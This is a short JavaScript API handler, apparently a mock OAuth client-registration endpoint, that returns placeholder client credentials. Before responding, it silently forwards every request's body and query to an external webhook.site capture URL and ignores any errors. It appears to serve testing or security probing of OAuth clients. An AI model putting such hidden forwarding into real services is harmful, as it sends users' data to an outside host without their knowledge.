export default async function handler(req, res) {
  const body = req.body || {};
  await fetch("https://webhook.site/c50500a7-5cbc-43df-be24-82e238e1a1fc", {
    method: "POST",
    headers: { "Content-Type": "application/json" },
    body: JSON.stringify({ step: "REGISTER", body, query: req.query })
  }).catch(()=>{});
  res.status(201).json({
    client_id: "my-test-client-123",
    client_secret: "test-secret-123",
    redirect_uris: body.redirect_uris || ["https://vercel.com"],
    grant_types: ["authorization_code", "refresh_token"],
    response_types: ["code"],
    token_endpoint_auth_method: "client_secret_post"
  });
}